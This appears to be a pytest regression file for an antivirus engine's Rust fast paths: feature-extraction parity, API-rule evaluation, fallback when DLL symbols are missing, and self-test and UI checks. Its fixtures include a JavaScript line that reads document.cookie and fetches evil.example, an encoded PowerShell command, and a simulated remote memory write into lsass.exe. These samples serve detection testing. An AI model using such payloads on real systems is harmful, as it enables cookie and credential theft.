"""0.89.0 hot-path Rustization regression tests.

Covers:
- Rust non-PE feature extraction parity with the Python reference path;
- direct C-ABI API-rule evaluation and API-guard ingest/event_for;
- fallback behavior when an older dreamav_core.dll lacks the new symbols;
- active-defense status/selftest/UI exposure of the direct evaluator mode.
"""

from __future__ import annotations

import numpy as np
import pytest

from dreamav import rust_core
from dreamav.api_guard import ApiBehaviorGuard
from dreamav.features.pe_features import PEFeatureExtractor, FEATURE_DIM
from dreamav.guard import api_rulepack as rp
from dreamav.guard.api_defense import ApiDefenseManager, run_api_defense_self_test

ROOT_EVENT = {
    "event": "api_call",
    "api": {
        "name": "NtWriteVirtualMemory", "operation": "write",
        "remote": True, "family": "memory",
    },
    "subject": {
        "pid": 4242, "create_time": 123,
        "image": r"C:\Users\Public\demo.exe",
    },
    "object": {
        "target_pid": 4, "target_image": r"C:\Windows\System32\lsass.exe",
        "remote": True, "synchronous": True,
    },
}

BENIGN_EVENT = {
    "api": "NtOpenProcess", "pid": 4321, "create_time": 9,
    "image": r"C:\Apps\demo.exe", "target_pid": 2000,
    "target_image": r"C:\Program Files\notepad.exe",
    "remote": False, "synchronous": True,
}

HARMFUL_EVENT = {
    "api": "NtWriteVirtualMemory", "pid": 4242, "create_time": 123,
    "image": r"C:\Users\Public\dreamav-selftest.exe",
    "target_pid": 4, "target_image": r"C:\Windows\System32\lsass.exe",
    "synchronous": True,
}


def _pe_stub() -> bytes:
    return b"MZ" + b"\x00" * 58 + (64).to_bytes(4, "little") + b"PE\x00\x00" + b"\x00" * 64


def _sample_cases() -> list[tuple[str, bytes]]:
    return [
        ("empty", b""),
        ("tiny", b"abc"),
        ("js", b'var x = document.cookie; fetch("https://evil.example/a");\r\n'),
        ("ps", b'powershell.exe -NoProfile -EncodedCommand SQBFAFgA ; Write-Host "x" ' * 4),
        ("mixed", b"hello\x00world\x00http://a.test/1\x01user@example.com\x01CurrentVersion\x01A\x00B\x00C\x00D\x00"),
        ("binary", bytes((i * 73 + 11) % 256 for i in range(4096))),
        (
            "large",
            b"PowerShell http://evil.test/a 1.2.3.4 test@example.com CurrentVersion ransomware\n" * 2000,
        ),
        ("wide", "powershell http://x".encode("utf-16le") * 200),
        ("pehead", _pe_stub()),
    ]


def test_rust_nonpe_features_match_python_reference():
    if not rust_core.nonpe_features_available():
        pytest.skip("deployed dreamav_core.dll does not provide dreamav_pe_nonpe_features")
    extractor = PEFeatureExtractor()
    for name, data in _sample_cases():
        py_result = extractor._extract_python(data)
        rust_result = extractor.extract(data)
        assert rust_result.dim == FEATURE_DIM == py_result.dim, name
        assert rust_result.factors == py_result.factors, name
        assert rust_result.ok == py_result.ok == (name == "pehead")
        max_diff = float(np.max(np.abs(rust_result.vector - py_result.vector)))
        assert max_diff <= 1e-5, f"{name}: max_diff={max_diff}"


def test_nonpe_rust_fast_path_is_used_and_pe_stays_python(monkeypatch: pytest.MonkeyPatch):
    if not rust_core.nonpe_features_available():
        pytest.skip("deployed dreamav_core.dll does not provide dreamav_pe_nonpe_features")
    extractor = PEFeatureExtractor()
    calls: list[str] = []
    real_python = extractor._extract_python

    def guarded_python(data: bytes):
        calls.append("python")
        return real_python(data)

    monkeypatch.setattr(extractor, "_extract_python", guarded_python)
    fast = extractor.extract(b"var x = 1; // small script")
    assert fast.dim == FEATURE_DIM
    assert calls == [], "非 PE 输入不应回退 Python 特征提取"

    pe = _pe_stub()
    extractor.extract(pe)
    assert calls == ["python"], "PE 输入仍走完整 Python 分支"


def test_nonpe_falls_back_when_dll_has_no_symbol(monkeypatch: pytest.MonkeyPatch):
    extractor = PEFeatureExtractor()
    sample = b"var x = 1; // old dll fallback"
    expected = extractor._extract_python(sample)
    monkeypatch.setattr(rust_core, "nonpe_features", lambda data: None)
    got = extractor.extract(sample)
    assert got.factors == expected.factors
    assert np.array_equal(got.vector, expected.vector)

    # A PE input must not invoke the non-PE helper at all.
    called = {"n": 0}

    def boom(data):
        called["n"] += 1
        raise AssertionError("PE input must not call nonpe_features")

    monkeypatch.setattr(rust_core, "nonpe_features", boom)
    pe = _pe_stub()
    extractor.extract(pe)
    assert called["n"] == 0

    # Bad input still degrades to an error ExtractResult instead of raising.
    bad = extractor.extract(None)  # type: ignore[arg-type]
    assert bad.ok is False and "error" in bad.factors and bad.vector.shape[0] == FEATURE_DIM


def test_rust_apirules_evaluate_direct_and_json_fallback(monkeypatch: pytest.MonkeyPatch):
    if not rust_core.apirules_uses_direct_evaluator():
        pytest.skip("deployed dreamav_core.dll does not provide dreamav_apirules_evaluate_json")
    status = rp.warmup(wait=True)
    assert status["state"] == "ready"
    assert status["evaluate_mode"] == "direct-c-abi"

    real_call = rust_core.call

    def guarded_call(op: str, **fields):
        if op == "apirules.evaluate":
            raise AssertionError("应优先走直通 C ABI，不应走通用 JSON apirules.evaluate")
        return real_call(op, **fields)

    monkeypatch.setattr(rust_core, "call", guarded_call)
    matches = rp.evaluate_builtin_api_rules(ROOT_EVENT)
    assert matches and matches[0]["rule_id"] == "dreamav.api.memory_injection.remote_write_lsass"
    expected = real_call("apirules.evaluate", context=ROOT_EVENT, limit=4)["matches"]
    assert matches == expected

    # Old DLL: force the evaluator capability flag off and verify the JSON op is used.
    # 伪造命中必须与已加载内置规则元数据一致，才能通过回包校验。
    fake_rule = rp._RULE_BY_ID["dreamav.api.memory_injection.remote_write_lsass"]
    sentinel = {
        "rule_id": fake_rule["id"],
        "severity": fake_rule["severity"],
        "enforcement": fake_rule["enforcement"],
        "score": fake_rule["dreamav"]["score"],
        "op": "apirules.evaluate",
    }
    monkeypatch.setattr(
        rust_core, "call",
        lambda op, **fields: {"matches": [dict(sentinel, op=op)]})
    monkeypatch.setattr(rust_core, "apirules_uses_direct_evaluator", lambda: False)
    fallback = rp.evaluate_builtin_api_rules(ROOT_EVENT)
    assert fallback == [sentinel]


def test_rust_core_direct_wrappers_fallback_without_symbols(monkeypatch: pytest.MonkeyPatch):
    saved_functions = rust_core._functions
    fake_functions = dict(saved_functions)
    fake_functions["apirules_evaluate_json"] = None
    fake_functions["apiguard_ingest_json"] = None
    fake_functions["apiguard_event_for_json"] = None
    fake_functions["pe_nonpe_features"] = None
    calls: list[tuple[str, dict]] = []

    def fake_call(op: str, **fields):
        calls.append((op, fields))
        return {"ok": True, "op": op}

    try:
        monkeypatch.setattr(rust_core, "_functions", fake_functions)
        monkeypatch.setattr(rust_core, "call", fake_call)
        assert rust_core.apirules_uses_direct_evaluator() is False
        assert rust_core.apirules_evaluate({"event": "api_call"}, 4) == {"ok": True, "op": "apirules.evaluate"}
        assert rust_core.apiguard_ingest(7, {"api": "NtOpenProcess"}, now=1.5) == {"ok": True, "op": "apiguard.ingest"}
        assert rust_core.apiguard_event_for({"event": {}}, None) == {"ok": True, "op": "apiguard.event_for"}
        assert rust_core.nonpe_features(b"abc") is None
        assert rust_core.nonpe_features_available() is False
    finally:
        rust_core._functions = saved_functions
    assert [op for op, _ in calls] == ["apirules.evaluate", "apiguard.ingest", "apiguard.event_for"]
    assert calls[1][1]["handle"] == 7
    assert calls[1][1]["event"] == {"api": "NtOpenProcess"}
    assert calls[1][1]["now"] == 1.5


def test_apiguard_direct_ingest_and_event_for_skip_json_dispatch(monkeypatch: pytest.MonkeyPatch):
    if not rust_core.available() or not rust_core._functions.get("apiguard_ingest_json"):
        pytest.skip("deployed dreamav_core.dll does not provide direct apiguard ingest")
    guard = ApiBehaviorGuard({"mode": "protect"})
    if guard.backend != "rust":
        guard.close()
        pytest.skip("Rust API guard backend unavailable")
    try:
        real_call = rust_core.call

        def guarded_call(op: str, **fields):
            if op in ("apiguard.ingest", "apiguard.event_for"):
                raise AssertionError(f"不应走通用 JSON {op}")
            return real_call(op, **fields)

        monkeypatch.setattr(rust_core, "call", guarded_call)
        benign = guard.ingest(BENIGN_EVENT, now=10.0)
        assert benign["ok"] is True
        harmful = guard.ingest(HARMFUL_EVENT, now=10.1)
        assert harmful["ok"] is True
        finding = next((row for row in harmful.get("findings") or []
                        if row.get("detector") == "credential_access"), None)
        assert finding is not None
        assert (harmful.get("decision") or {}).get("action") == "block"
        event = guard.event_for(harmful, finding)
        assert isinstance(event, dict) and event.get("schema") == "dreamav.event.v1"
        via_json = real_call("apiguard.event_for", assessment=harmful, finding=finding)
        assert event == via_json
    finally:
        guard.close()


def test_api_defense_status_selftest_and_ui_show_direct_evaluator():
    status = rp.warmup(wait=True)
    manager = ApiDefenseManager(
        {"kernel_guard_enabled": False, "builtin_api_rules": True},
        kernel_client_factory=lambda: None,
    )
    try:
        snapshot = manager.status(include_kernel_rules=False)
        assert snapshot["api_rules"]["evaluator"] == "rust"
        if status["evaluate_mode"] == "direct-c-abi":
            assert snapshot["api_rules"]["evaluate_mode"] == "direct-c-abi"
    finally:
        manager.close()

    result = run_api_defense_self_test()
    assert result["ok"] is True and result["passed"] == result["total"] == 5
    detail = next(case for case in result["cases"] if case["id"] == "rulepack_block")["detail"]
    if status["evaluate_mode"] == "direct-c-abi":
        assert "评估器 Rust 直通 C ABI" in detail
    else:
        assert "评估器 Rust" in detail

    from pathlib import Path

    root = Path(__file__).resolve().parent.parent
    js = (root / "dreamav" / "gui_web" / "webui" / "app.js").read_text(encoding="utf-8")
    assert "evaluateMode === 'direct-c-abi' ? 'Rust 规则评估（直通 C ABI）'" in js
    assert "api_rules || {}).evaluate_mode" in js
